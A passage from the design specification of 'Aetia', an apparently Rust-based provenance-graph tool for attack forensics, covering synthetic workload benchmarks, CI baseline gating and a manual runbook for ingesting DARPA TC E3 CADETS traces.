the file count held constant, the fraction rises, to 0.9465. The statistic is
the median because a single node is not usable: the busiest file's ratio
ranged from 0.059 to 8.940 across ten seeds, and rose ninefold at seed 5. Six
sampled nodes were still unstable (seed 7's small-scale median reached
0.7033); twelve settle. No rate is claimed. The fall is sub-linear in any case,
and real provenance closures are expected to fall faster. The test also floors
the large median closure at 40 nodes, so a collapse of connectivity cannot
register as improved locality (at seed 7, scales 10,000 and 100,000, the
closure once collapsed to 32 of 4,031 nodes and every ratio check still
passed).

**Stated limitation: with the entity population held constant, a longer trace
still saturates (0.9465).** That is the honest boundary of what the locality
work achieved, and what a future generator plan would attack.

At `--quick` (scale 5,000, seed 42, 200 nodes) `nodes_in_result` is 82 (41.0%)
for `why_busiest_file`, 83 (41.5%) for `why_median_touched_file`, 60 (30.0%) for
`why_deepest_tail`, 140 (70.0%) for `impact_mid_depth_process`, and 8 (4.0%) for
`why_busiest_file_at_mid`. **The time bound, not the choice of target, is what
produces a realistic closure:** every unbounded `why` still reaches 30-42% of
the graph and `impact` reaches 70%, while the bounded case reaches 4%. The query
set also now contains `why_busiest_file_budgeted`, so the truncated-frontier
path (`max_nodes` of 8, `truncation_reason == MaxNodes`) is exercised; its 8
nodes is its cap, not an independent measurement. `mid_time`, the midpoint of
the generated timeline, is reported by the generator as part of
`SyntheticTargets` rather than inferred by the benchmark.

There is no typical case to claim. `why_median_touched_file` is selected as the
median of touched files by touch count and is a second, structurally different
target, but touch count does not predict closure size: 83 nodes against the
hub's 82 at `--quick`, and 142 against 38 at 8,000 events. `busiest_file` is
therefore not a worst case and the median-touched file is not a typical one, and
no ordering between them may be asserted.

Roughly one record in fifty is unmappable, interleaved so severance lands
mid-trace. Most name a process and file that mapped edges also name, so drops
attribute to real nodes; a few name an entity nothing else references, which
exercises `unattributable_drops`. Queries then legitimately report `complete:
false` with a non-empty `severed_at`. At `--quick` this changes the baseline
from zero to `events_unsupported` 100, `unattributable_drops` 110 and
`severed_nodes` 67 (40 inbound, 27 outbound), so drop accounting and severance
are measured rather than idle. The baseline also moved from 300 nodes to 200
(files 250 to 150, processes unchanged at 50) with edges unchanged at 5,049;
`duplicate_edge_ratio_millionths` rose from 379,283 to 896,613, because a
process making many events over a few files repeats pairs constantly, as real
telemetry does; and `degree_p50` went from 13 to 24 and `degree_p99` from 260 to
468. Only three of fourteen edge kinds and two of five node kinds occur.

**What is still unproven.** The neighbourhood width, the working-set sizes and
the window lengths were picked and then measured; none is derived from real
telemetry. Asserting that a closure fraction falls is not asserting that it
falls at the right rate, and a fixed population still saturates. These figures
await the DARPA TC E3 run (§10) before they can be called representative, and
no latency figure from this workload should be quoted as describing a
provenance query. `query_nodes_in_result` now has real dynamic range (4% to
70% across the cases) and is a usable gated metric alongside `edges_examined`.

The emitted Avro container is not byte-identical between runs — `apache-avro`
writes a random sync marker — but no metric depends on that. File size is
stable, record order is the order the generator emits, and every deterministic
metric is a function of content and read order.

### Evaluation: two distinct concepts

**Status: specified, not implemented.** The retrieval metrics and the
ground-truth loader below describe a design, not shipped behaviour: `aetia
bench` has no `eval` subcommand. They need the DARPA TC E3 labels, which are
not in hand — `README-E3.md` links a TA5.1 ground-truth report that could not
be retrieved — and they get their own plan once those labels exist, designed
against the real format rather than a guess at it. The separation of retrieval
from causal correctness below is a binding requirement on that plan.

The harness will measure **retrieval** quality. It will not, and must not be
described as, establishing **causal correctness**. These are kept separate in
every report and every claim.

**(a) Node-set retrieval metrics.** Precision, recall, and F1 of the node set
returned by a query against a labeled set of attack entities, together with
**result size** — the figure any future reduction technique must beat. These
metrics say how well Aetia retrieves the entities an analyst cares about. They
say nothing about whether the edges connecting those nodes describe genuine
causal relationships: an identical node set can be produced by a graph whose
edges are wrong.

**(b) Causal correctness.** Established by different means entirely — the
model's direction invariants, the fixture suite (particularly
`false-dependency`, which is defined by an edge that must be absent), the
timestamp-monotonicity property test, and the `source_offset` evidence chain
that lets any individual edge be traced to the originating telemetry record.

`aetia-bench` must report the two under separate headings, and no summary figure
combines them. Reporting node-set F1 as evidence of causal correctness would
claim more than the benchmark establishes.

### Ground-truth format

**Status: specified, not implemented.** There is no ground-truth loader and no
label file in the repository. This format is a placeholder for the plan
referred to under "Evaluation: two distinct concepts", which supersedes it
once the real TC E3 labels have been read.

Aetia-owned, expected to require one revision once the official TC E3
ground-truth documentation has been read:

```toml
[scenario]
name = "cadets-e3-bovia"
dataset = "darpa-tc-e3-cadets"

[[attack_entity]]
uuid = "…"
role = "entry"        # entry | payload | c2 | artifact

[[query]]
kind = "why"
selector = "path:/tmp/vUgefal"
at = "…"
expect_contains = ["…"]
expect_absent   = ["…"]
```

### Continuous integration

GitHub Actions on `ubuntu-latest`, on every push to `main`, every pull
request, and on manual dispatch: `cargo fmt --check`, `cargo clippy --workspace
--all-targets -- -D warnings`, `cargo test --workspace`, then `aetia bench all
--quick` compared against `bench/baselines/quick.json`, with the step required
to print `baseline: matches` — exiting zero is not evidence a comparison
happened, since a run given no `--baseline` also exits zero. The toolchain
comes from `rust-toolchain.toml`, which pins the channel (`stable`) and the
components but **not** a fixed version: CI and local builds each use whatever
stable they have, so a new stable carrying a new lint can fail
`clippy -D warnings` with nothing in this repository having changed. A missing
baseline fails the run, and `UPDATE_BASELINE` is refused outright when `CI` is
set, because blessing there would overwrite the gate instead of running it. `results.json` is uploaded as an artifact so the
machine-dependent figures are inspectable without gating anything.

Platform status: **observed, for this baseline.** `bench/baselines/quick.json`
as blessed by commit `e7c2120` — 200 nodes, six query cases, non-zero
severance — was blessed on Windows and reproduced exactly on `ubuntu-latest`
in run 44939187435: the step printed `baseline: matches` with 200 nodes and
5,049 edges and no metric differing anywhere in the `deterministic` subtree.
The machine-dependent tier differed as it should — 261,858 events/sec and
12.2 MB peak RSS on the runner against 214,893 and 14.4 MB on the blessing
machine — which is the two-tier split doing what it was built for. The
previous baseline was separately observed to reproduce (PR #1, run
43924041343, 300 nodes), so the property has now held across two distinct
blessings.

That is two observations on one Linux runner, not a proof. The reasons the
design expects it — explicit widths, fixed 64-byte alignment,
insertion-ordered interning, no `usize` in any stored struct — are supported
by runs rather than by argument alone, but a third platform is untested. If a
metric ever differs on another platform, establish whether it is genuinely
platform-dependent and move it to the machine-dependent tier with the reason
recorded. Do not re-bless until it passes: that converts the gate into a
no-op while leaving it green.

**A re-bless resets this paragraph's evidence**, because the paragraph
describes a specific blessed file rather than the format in general. That
condition is machine-checked rather than left to whoever re-blesses:
`bench/baselines/quick.platform-verified` records the digest of the baseline
these figures were observed against, and CI's "Platform evidence is current"
step fails when the committed baseline no longer matches it. The check runs
after the gate, so a deliberate re-bless yields a passing gate and a failing
evidence check — and that run's own log is the proof needed to re-establish
the record. Deleting the evidence file together with this claim is an equally
valid resolution, and CI checks that too: the file may not be removed while
this paragraph still asserts the observation.

The check enforces the claim's validity condition, not the claim. It
establishes that the evidence names the committed artifact; only a CI run
establishes that the evidence is true. The digest is taken with carriage
returns stripped, so a Windows checkout and a Linux runner agree on it.

There are two tiers, not three, and they are the two structs. The gated tier
is every field of `Deterministic`, asserted EXACTLY against committed
baselines in `bench/baselines/`; the recorded tier is every field of
`Measured`, written to `results.json` and never gating a build. This
specification deliberately does not enumerate the members: the comparator
holds no list of fields, and a prose list here would reintroduce exactly the
hand-maintained copy that the design exists to abolish — and would be wrong
already, since an earlier draft of this paragraph omitted the `nodes` and
`edges` totals. Read the structs.

An earlier draft added a middle tier where performance metrics failed past a
regression threshold. Nothing occupies it: the only metric that is both
performance and deterministic is per-section bytes, and that is better
asserted exactly, because a size change is intended or it is a bug and a
threshold would let drift accumulate silently. A threshold tier arrives with a
metric that needs one.

The results document separates the tiers structurally and the comparator diffs
the whole `deterministic` subtree, never a list of fields — so a new
deterministic metric is gated as soon as it is added, and a baseline written
before a metric existed is a mismatch, not a pass. Baselines are blessed with
`UPDATE_BASELINE=1`, matching `UPDATE_GOLDEN=1` for the golden files. A
missing baseline is an error, never an implicit bless, so a deleted or
mis-pathed file cannot turn the gate green. A baseline belongs to the command that blessed it:
`bench/baselines/quick.json` is blessed from `aetia bench all --quick`, so a
`build` run does not match it. `UPDATE_BASELINE` is honoured only as `1` or
`true`: testing for the variable's presence made `UPDATE_BASELINE=0` bless,
rewriting the gate's own reference and exiting zero.

The platform question is recorded above, under the CI subsection; it is not
restated here.

## 10. Real CADETS E3 Gate

No dataset is present locally. Development proceeds fixture-first; the real run
is a documented manual gate, never part of CI.

The CADETS CDM18 adapter and `aetia build` exist, so this gate is executable
rather than aspirational. **Appendix A** at the end of this document is the
runbook: how to obtain the data, how to build and inspect a snapshot, how to
read the ingest summary, and what the adapter's known limits are. Those limits
— process subjects only, bookkeeping events excluded, paths sourced from events
rather than file objects — bound what any resulting figure can claim.

Appendix A defines the checklist: full ingest of the trace, `IngestReport`
captured, graph statistics recorded, ground-truth evaluation executed, and the
resulting numbers published against the exact commit hash that produced them.

Until that gate is executed, no performance or evaluation figure derived from
fixtures may be presented as a CADETS result.

## 11. Post-v0.1 Checkpoints

Deliberately excluded from v0.1. Each requires its own design pass.

- Query language.
- ATLAS adapter; further DARPA TC datasets including E5.
- PyO3 Python bindings over the stabilized Rust API.
- Live telemetry adapters: auditd, Sysmon, Falco, Tetragon.
- Graph reduction: CPR-style merging, duplicate-edge collapse in the graph,
  redundant-dependency elimination.
- Entity-version materialization as a builder option, behind the existing query
  API.
- Incremental, mutable, or streaming snapshots; alternate storage engines
  behind the `Graph` abstraction.
- Export to GraphML, Neo4j, Kuzu, Arrow/Parquet as interchange targets.
- Visualization.
- `count_paths` and k-path enumeration, with documented multiplicity semantics.

No database, graph framework, async runtime, or generic storage trait is to be
introduced during v0.1 implementation.

---

## Appendix A. Running Aetia against DARPA TC E3 CADETS

This appendix is the operational runbook for the gate in section 10. It is kept
in this document rather than a file of its own so the project ships one
specification, not a shelf of documents.

This is a manual gate, executed once when the data is available. It is
deliberately not part of CI: the input is large — the README states no size —
and lives behind a third-party download.

Build the binary once with `cargo build --release -p aetia-cli`. Commands below
are written as `aetia`; run `./target/release/aetia` or put it on your `PATH`.

### 1. Get the data

The E3 release is indexed by `README-E3.md` in
`github.com/darpa-i2o/Transparent-Computing`, which links a Google Drive folder
hosted by Five Directions Inc. From it you need:

- `data/cadets/` — the CADETS traces. The README lists
  `ta1-cadets-e3-official`, `ta1-cadets-e3-official-1` and
  `ta1-cadets-e3-official-2` among the topics containing good data, and says
  only that some topics do not. It calls these *topics*, not files, and gives
  no filenames, extensions or sizes for what is in the Drive folder — so match
  what you find there against that list rather than expecting those names
  verbatim. The commands below call the one you picked `<trace>`.

  If what you download is compressed or archived, decompress it first: `aetia
  build` reads an Avro file, not an archive. The README does not say what
  format the Drive files arrive in.
- `schema/TCCDMDatum.avsc` — only needed if a file turns out not to be an Avro
  object container. `aetia build` will tell you if so.

There is deliberately no fetch script. The release lives in a Google Drive
folder and Drive does not serve those files to an unattended downloader;
anything claiming to automate this would be a script that silently fetches
nothing. Download by hand: open the Drive folder linked from that README, take
what corresponds to the three topics above from `data/cadets/`, and take
`schema/TCCDMDatum.avsc` only if a build reports that an input is not an Avro
object container.

Do not commit any of it. `.gitignore` excludes `*.aetia` snapshots and the E3
schema and tarball paths, but **not** trace files — a trace placed inside the
repository is not ignored and could be committed. Keep the data outside the
repository: it is third-party, it is large, and this section makes the dataset
a documented gate rather than a checked-in fixture.

### 2. Build a snapshot

    aetia build path/to/<trace> -o cadets-e3.aetia

If the build fails with "file is not an Avro object container; pass --schema",
pass the schema:

    aetia build path/to/<trace> -o cadets-e3.aetia \
        --schema path/to/TCCDMDatum.avsc

The input is read twice: pass one indexes entities, pass two maps events. Allow
for twice the I/O of the file size.

**Check `truncated` first.** The last line of the summary is either
`read: complete` or `READ TRUNCATED`. If it is `READ TRUNCATED`, the Avro
stream hit a decode error, everything after that point in the file was never
read, and the graph is partial. Do that check before trusting any other number
on the page. A truncated read also produces `whose object was never defined`
events downstream: pass one never reached the records that define those
objects, so they are artefacts of the truncation, not real dangling references.

Record these from the summary. Pass one is the line starting `pass one:`:

- `records`, `entities`, `unsupported`, `malformed`, `duplicates`,
  `kind conflicts`, and whether the read was truncated (the last line).

Also record the `severed nodes` and `unattributable drops` lines. They do not
sum to anything and are not two halves of the drop total: `severed nodes`
counts NODES, `unattributable drops` counts ATTRIBUTIONS, one drop can mark two
nodes and many drops can mark one node, and a node marked in both directions is
counted once in the total and once in each direction. Read each on its own —
`severed nodes` says how much of the graph has a known gap at its edge, and
`unattributable drops` says how many attributions named an entity no mapped
edge ever named, so the gap could not be placed on a node at all. Reconciling
either against `dropped` will not balance, and nothing is missing when it does
not.

Pass two is the line starting `events seen:`:

- `events seen`, `mapped`, `dropped`, `malformed`, `unsupported`.

Those two lines are **two passes over the same file, not independent totals**.
A record whose envelope is damaged is counted malformed by both, so a single
damaged record shows up as `malformed: 1` on the `pass one:` line *and*
`malformed: 1` on the `events seen:` line — that is one record, not two. And
`events seen` counts CDM `Event` records plus the records pass two could not
identify, not every record in the file: a ten-record file holding three events
and one damaged record reports `events seen: 4`. Transcribe
both lines as they are printed, and read them with that in mind; the summary
itself says so in its `note:` line.

Then the `attribute conflicts`, `kind collisions` and `duplicate edges` line,
`nodes` and `edges` from the second line, the `node kinds:` and `edge kinds:`
breakdowns under it, and every
`unsupported entity records: N x <reason>` and
`unsupported events: N x <reason>` line. Those numbers are the ingest result.
The reason lines say what the unsupported counts are made of; see "Known
limits" for which are expected.

`--strict` fails the build, and writes no snapshot, on exactly four
conditions: a malformed record, a kind conflict, a truncated read, and an event
the graph rejects. It never fails on `unsupported` or `duplicates`. Unsupported
records are ubiquitous in a real CADETS trace, so `--strict` is usable on real
data.

`--limit N` reads only the first N source records, in both passes, for a quick
sample; the summary says `CUT SHORT BY LIMIT`. The entity set is bounded too,
so events whose subject or object is defined after record N are counted as
`never defined`. That is expected under `--limit`, not a damaged file. `--strict`
judges only the records read.

### 3. Inspect what was built

    aetia inspect cadets-e3.aetia
    aetia inspect cadets-e3.aetia --verify

`--verify` checksums every section and is slow by design; the plain form is
O(1) and is what you would use routinely. `--format json` is also accepted.

`inspect` also reports `severed nodes` (how many nodes lost an edge at ingest,
and in which direction) and `unattributable drops`, so a snapshot can describe
its own drops long after the build summary has scrolled away.

### 4. Ask the question the project exists to answer

The TA5.1 ground-truth report for E3, under `ground truth/` in the same
release, is what names the CADETS attack artifacts. `/tmp/vUgefal` is the path
this project uses as its worked example; `README-E3.md` itself does not mention
it, so confirm it against that report and substitute whatever path the report
actually names.

    aetia why cadets-e3.aetia /tmp/vUgefal
    aetia why cadets-e3.aetia /tmp/vUgefal --format json > why.json

A bare argument is read as a file path; `path:/tmp/vUgefal` is equivalent. Exit
status 2 means no entity matched that path. If the selector matches several
entities, `why` can be narrowed with `--node <id>`.

Expect the path to resolve to more than one entity — a path that is created,
deleted and recreated is several objects in CDM, and Aetia explains all of
them rather than collapsing them.

A node marked `[severed frontier]` is where an explanation stops because
records the adapter could not use would have continued it. The reason beside it
is the drop reason, so "Reading the drop breakdown" says whether it is an
expected gap or damage. `--fail-on-truncated` exits 3 for this as well as for a
budget cap.

### 5. Record the result

Write the numbers from steps 2 and 4 into the README alongside the exact
commit hash that produced them. Until that is done, no figure derived from the
fixtures may be presented as a CADETS result.

### Known limits of this adapter

#### Reading the drop breakdown

Every `unsupported entity records` and `unsupported events` line carries a
reason. Each is either a GAP (this adapter has no mapping; expected in v0.1,
ignore it) or DAMAGE (the input is not what CDM says it should be; investigate
it). A large `unsupported` total on real data is normal; it is the reasons that
matter.

Entity-side reasons (`unsupported entity records`):

- `<Type>`: GAP, a type with no mapping (e.g. `SrcSinkObject`). The mapped types
  are `Subject`, `FileObject`, `UnnamedPipeObject`, `NetFlowObject` and
  `Principal`.
- `Subject of type <T>`: GAP, a subject that is not a process.
- `<Type> with an undecodable uuid`: DAMAGE, a mapped type whose `uuid` is
  missing or does not decode.
- `Subject with a missing or unreadable type`: DAMAGE.
- `<Type> that could not be mapped`: DAMAGE, a mapped type that failed for a
  reason not listed above. This is a catch-all with no reachable path today —
  every mapped type succeeds once its uuid decodes — so if you ever see it,
  something about the input is outside everything described here.

Event-side reasons (`unsupported events`):

- `<Type> on <Kind>`: GAP, no edge for that event type against that kind of
  object. These are bookkeeping events like `EVENT_OPEN`, and pipe *creation*
  (`EVENT_CREATE_OBJECT` on a `Pipe`), since there is no `PipeCreate` edge.
  Pipe reads and writes do map, to `PipeRead` and `PipeWrite`.
- `<Type> from <Kind> to <Kind>`: GAP, the edge exists but neither orientation
  of its endpoints accepts these two kinds.
- `<Type> without a subject` and `<Type> without a predicate object`: GAP, the
  event names no endpoint on that side. Both fields are `["null","UUID"]` in the
  CDM18 schema, so a null is legal and common; an edge needs two endpoints, so
  there is nothing here to map.
- `<Type> whose subject was never defined` and `<Type> whose object was never
  defined`: DAMAGE, a dangling UUID, since no record in the file defines it. A
  truncated read also produces these, because pass one never reached the
  defining records. Check the `read:` line to tell the two apart.
- `<Type> with a timestamp of zero or less`: DAMAGE, `timestampNanos` is not a
  time. The edge such an event would produce precedes every real event, so it
  would be admissible as an ancestor of anything — a false dependency
  manufactured from damaged input. The event is dropped rather than emitted.
  Wrong time *units* (seconds or microseconds where nanos are expected) are a
  different problem and are not detected.

**Drops are all counted; only some are attributed.** A node is marked severed —
and so can turn an answer's terminal into a `[severed frontier]` — only for
event types this adapter models as influence. A dropped bookkeeping event
(`EVENT_OPEN`, `EVENT_CLOSE`, `EVENT_LSEEK`) lost no causal edge, so it appears
in the breakdown above and marks nothing. Pipe creation is the same: the fork
edge already carries the link. A drop that does attribute is one that lost a
real edge, which includes a modelled flow whose object kind this model has no
edge for. Without that restriction, events that touch nearly every process and
file on a real trace would make nearly every terminal a severed frontier and
`complete: false` the answer to every query.

Separately from the breakdown, the `malformed` and `kind conflicts` counts are
damage, and `--strict` rejects them.

#### Modelling choices

- Only `SUBJECT_PROCESS` subjects become nodes. Threads, units and basic blocks
  are counted as unsupported (`Subject of type <T>`).
- Bookkeeping events — open, close, seek, dup, exit and the rest — are
  deliberately not edges. They describe access, not influence.
- `ppid` is never populated; the parent relationship reaches the graph as a
  `Spawn` edge instead.
- A file's path comes only from an event's `predicateObjectPath`, because
  CDM18's `FileObject` carries no path field. A file touched by no
  path-carrying event stays unnamed.

---

## Appendix B. Workload measurements

The evidence behind §9's workload claims and the three bounds its property
asserts. Recorded here because the git history preserves the decisions but not
the measurements that forced them, and because every figure below was obtained
by running the code rather than by derivation. All measurements are at commit
`5505883` unless stated.

Reproduce any of them with `aetia bench all --scale N --seed S`, or for the
closure medians with `cargo test -p aetia-bench --test workload_locality --
--nocapture`.

### B.1 Workload parameters

| parameter | value | where |
|---|---|---|
| processes | `max(2, scale / 100)` | `synthetic.rs` |
| files | `max(2, scale / 20)` | `synthetic.rs` |
| neighbourhood width `W` | 16, an **absolute** constant | `NEIGHBOURHOOD` |
| working-set size | `2 + skewed(31)`, deduped | `working_set` |
| skew | `u³` inside the neighbourhood | `skewed_index` |
| window length | `1 + skewed(remaining)`, child opens inside parent | fork loop |
| unmappable records | 1 in 50, of which 1 in 500 names two ghosts | event loop |
| `--quick` | scale 5,000, seed 42, 5 iterations | `bench_cmd.rs` |
| property-test seeds | 5, 7, 42 at scales 2,000 and 20,000 | `workload_locality.rs` |

`W` must stay absolute. Writers per file is `P·W/F`, which is scale-invariant
only while `W` is a constant; a width proportional to the file count holds the
closure fraction constant, which is the defect the neighbourhood mechanism
replaced.

### B.2 Why the statistic is a median over sampled nodes

The first version of the property measured one node's closure — `busiest_file`
— at two scales. That is a single-sample statistic and it is seed-dominated.
Measured ratios of the 20,000-event fraction to the 2,000-event fraction:

| seed | single-node (`busiest_file`) | median over ~12 sampled File nodes |
|---|---|---|
| 1 | 0.068 | 0.217 |
| 2 | 0.059 | 0.224 |
| 3 | 0.552 | 0.273 |
| 5 | **8.940** | 0.618 |
| 7 | 0.479 | 0.308 |
| 11 | 0.420 | 0.200 |
| 42 | 0.173 | 0.249 |
| 99 | 0.059 | 0.116 |

The single-node ratio spans 0.059 to 8.940 — at seed 5 the fraction *rises*
ninefold — and only 4 of 10 seeds satisfied the original assertions. The
median falls at every seed. Sample size matters: at 6 sampled nodes the
medians are still unstable (seed 7's small-scale median reaches 0.7033,
breaching the ceiling), and at 12 they settle. Twelve is a measured floor, not
a preference.

### B.3 The three bounds and what each is worth

Measured at 12 sampled nodes, seeds 5/7/42, scales 2,000 and 20,000. Medians
of even-sized samples resolve to the upper-middle element (index `len / 2`).

| seed | median frac @2k | median frac @20k | ratio | median closure @20k |
|---|---|---|---|---|
| 5 | 0.3295 | 0.1738 | 0.527 | 146 |
| 7 | 0.6374 | 0.1779 | 0.279 | 145 |
| 42 | 0.3659 | 0.0857 | 0.234 | 70 |

Bounds, each set by rounding the worst case up to the next 0.05 and adding
0.10 of headroom:

- saturation ceiling `small ≤ 0.70` against a worst case of 0.6374
- trend `large ≤ small × 0.65` against a worst case of 0.527
- connectivity floor `large closure ≥ 40` against a worst case of 70

### B.4 Mutation results

Ten mutations run with the exact pins stripped, so only the bounds were under
test. All ten were caught, and each bound catches a class the others do not.

| mutation | caught by | observed |
|---|---|---|
| `NEIGHBOURHOOD` = 64 | ceiling | small median 0.9277 |
| `files = scale / 40` | ceiling | 0.7966 |
| `files = scale / 80` | ceiling | 0.8810 |
| files fixed at 200 | ratio | 7.2 |
| files fixed at 400 | ratio | 4.1 |
| files fixed at 100 | ratio | seed 5: 0.3295 → 0.9060, ratio 2.7494 |
| `NEIGHBOURHOOD` = 2 | floor | large closure 7 |
| `NEIGHBOURHOOD` = 4 | floor | 23 |
| `NEIGHBOURHOOD` = 8 | floor | 22 at seed 42 |
| `files = scale / 5` | floor | 25 |
| `files = scale / 10` | floor | 20 |

Separately, with the pins active: doubling `NEIGHBOURHOOD` to 32 fails the
property. Before the fix it *passed more comfortably* than the real
generator — small median 0.9787, ratio 0.284 — because a ratio of two
fractions can always be improved by saturating the smaller one. That is why
the ceiling exists.

Two known characteristics of the floor, neither a defect:

- It also fires on **tighter** neighbourhoods (widths 2, 4 and 8 give closures
  of 7, 23 and 22), so tuning toward stronger locality needs a deliberate
  re-bless. Do not lower it to avoid that.
- A collapse to between 40 and 69 nodes at seed 42 would not trip it. A narrow
  gap, not removable slack.

### B.5 Why the fall is about system size, not trace length

The property's first rationale claimed a closure's size is roughly independent
of trace length, so a 10× longer trace must make the closure a smaller
fraction of the graph. That describes an experiment this generator does not
run.

Holding the file count constant at 100 so that `W/F` stops shrinking, the
fraction **rose** from 0.6374 at 2,000 events to 0.9465 (283/299) at 20,000 —
a ratio of 1.485. So the fall comes from the entity population growing with
scale (one file per 20 events), not from locality bounding a closure as a
trace lengthens. A 10× longer trace of one host has roughly the same file
population; this generator grows the population too.

The claim §9 makes is therefore the one that measurement supports: **as the
system grows, a typical closure covers a smaller fraction of it.** With the
population held constant, a longer trace still saturates. That is the boundary
of what the locality work achieved and the target for any future generator
work.

### B.6 The mechanism that failed first

Working sets drawn from the whole file range with the global skew — small sets,
but globally sampled — did not work: the low-index hub files sat in nearly
every process's working set, and `busiest_file` is one of them by
construction. Measured 86.6% of nodes reached at scale 5,000 and 90.3% at
50,000: *rising*, against the pre-locality 99.7% and 99.1%. Small sets drawn
globally are sampling, not locality; one shared hub reconnects everything the
small sets were meant to separate. Neighbourhoods replaced it.

### B.7 Closure sizes by query case

At `--quick` (scale 5,000, seed 42, 200 nodes), `nodes_in_result`:

| case | nodes | share |
|---|---|---|
| `why_busiest_file` | 82 | 41.0% |
| `why_median_touched_file` | 83 | 41.5% |
| `why_deepest_tail` | 60 | 30.0% |
| `impact_mid_depth_process` | 140 | 70.0% |
| `why_busiest_file_at_mid` | **8** | **4.0%** |
| `why_busiest_file_budgeted` | 8 | 4.0% (its cap, not a measurement) |

Touch count does not predict closure size: the median-touched file's closure
is 83 against the hub's 82 here, and 142 against 38 at 8,000 events. So
`busiest_file` is not a worst case and no ordering between the two is
asserted.

The time bound, not the choice of target, is what produces a closure
resembling a real scoped query.
